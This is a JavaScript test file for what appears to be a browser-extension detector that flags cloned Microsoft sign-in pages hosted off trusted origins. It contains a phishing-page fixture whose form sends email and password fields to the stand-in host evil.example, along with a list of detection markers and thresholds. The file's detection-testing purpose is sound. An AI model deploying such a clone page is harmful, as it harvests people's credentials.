import assert from "node:assert/strict";
import fs from "node:fs";
import test from "node:test";
import vm from "node:vm";
import { aitmOriginShouldBlock } from "./aitm-origin.js";
import { evaluatePageWithRules } from "./rules-engine-core.js";

const condition = {
  microsoft_source_markers: [
    "idPartnerPL",
    "loginfmt",
    "urlMsaSignUp",
    "flowToken",
    "aadcdn\\.msauth\\.net",
    "aadcdn\\.msftauth\\.net",
    "aadcdn\\.msftauthimages\\.net",
    "<img[^>]+alt\\s*=\\s*[\"']Microsoft[\"']",
    "Sign-in options",
    "No account\\?\\s*Create one",
    "Can[''']?t access your account",
    "<title[^>]*>\\s*Sign in to your account\\s*</title>",
  ],
  minimum_marker_matches: 3,
  require_credential_input: true,
  require_non_trusted_host: true,
};

const tycoonClone = `<!DOCTYPE html>
<html>
<head><title>Sign in to your account</title></head>
<body>
  <img alt="Microsoft" src="logo.png">
  <a href="#">Sign-in options</a>
  <a href="#">Can't access your account</a>
  <form method="post" action="https://evil.example/collect">
    <input type="email" name="email">
    <input type="password" name="passwd">
    <button type="submit">Next</button>
  </form>
</body>
</html>`;

function extractFunction(source, name) {
  const start = source.indexOf(`function ${name}(`);
  if (start < 0) {
    throw new Error(`Missing function ${name}`);
  }
  const open = source.indexOf("{", start);
  let depth = 0;
  for (let i = open; i < source.length; i++) {
    if (source[i] === "{") {
      depth++;
    } else if (source[i] === "}") {
      depth--;
      if (depth === 0) {
        return source.slice(start, i + 1);
      }
    }
  }
  throw new Error(`Unterminated function ${name}`);
}

const contentSource = fs.readFileSync(
  new URL("../content.js", import.meta.url),
  "utf8"
);
const contentShouldBlock = vm.runInNewContext(
  `${extractFunction(contentSource, "aitmOriginShouldBlock")}\naitmOriginShouldBlock;`
);

test("visible Microsoft login clone without DOM hooks is blocked", () => {
  assert.equal(aitmOriginShouldBlock(tycoonClone, false, condition), true);
  assert.equal(contentShouldBlock(tycoonClone, false, condition), true);
});

test("the same clone on a trusted host is not blocked", () => {
  assert.equal(aitmOriginShouldBlock(tycoonClone, true, condition), false);
  assert.equal(contentShouldBlock(tycoonClone, true, condition), false);
});

test("fewer than three markers does not block", () => {
  const thin = `<title>Sign in to your account</title>
    <a>Sign-in options</a>
    <input type="password" name="passwd">`;
  assert.equal(aitmOriginShouldBlock(thin, false, condition), false);
});

test("three markers without a credential field does not block", () => {
  const article = `<title>Sign in to your account</title>
    <img alt="Microsoft" src="logo.png">
    <p>Sign-in options</p>
    <p>Can't access your account</p>`;
  assert.equal(aitmOriginShouldBlock(article, false, condition), false);
});

test("an ordinary password form is not blocked", () => {
  const bank = `<title>Bank sign in</title>
    <form action="/login"><input type="password" name="passwd"></form>`;
  assert.equal(aitmOriginShouldBlock(bank, false, condition), false);
});

test("content script evaluates the rule before abandoning non-logon pages", () => {
  const enforceAt = contentSource.indexOf("await enforceAitmOriginBlock(");
  const logonAt = contentSource.indexOf(
    "const isMSLogon = isMicrosoftLogonPage()",
    enforceAt
  );
  const caseAt = contentSource.indexOf('case "aitm_origin_validation"');
  assert.ok(enforceAt > 0, "missing early AiTM enforcement");
  assert.ok(
    logonAt > enforceAt,
    "AiTM check does not run before logon classification"
  );
  assert.ok(caseAt > 0, "runBlockingRules ignores aitm_origin_validation");
});

test("playground blocks the clone and passes a trusted login origin", () => {
  const rulesJson = {
    version: "test",
    trusted_login_patterns: ["^https://login\\.microsoftonline\\.com$"],
    microsoft_domain_patterns: [],
    phishing_indicators: [],
    blocking_rules: [
      {
        id: "aitm_microsoft_markers_off_origin",
        type: "aitm_origin_validation",
        description: "AiTM markers",
        condition,
      },
    ],
  };

  const blocked = evaluatePageWithRules({
    rulesJson,
    pageSource: tycoonClone,
    url: "https://evil.example/signin",
  });
  assert.equal(blocked.blocking.shouldBlock, true);
  assert.equal(blocked.finalDecision, "block");
  assert.deepEqual(blocked.blocking.triggeredRuleIds, [
    "aitm_microsoft_markers_off_origin",
  ]);

  const trusted = evaluatePageWithRules({
    rulesJson,
    pageSource: tycoonClone,
    url: "https://login.microsoftonline.com/common/oauth2/v2.0/authorize",
  });
  assert.equal(trusted.blocking.shouldBlock, false);
  assert.equal(trusted.finalDecision, "pass");
});
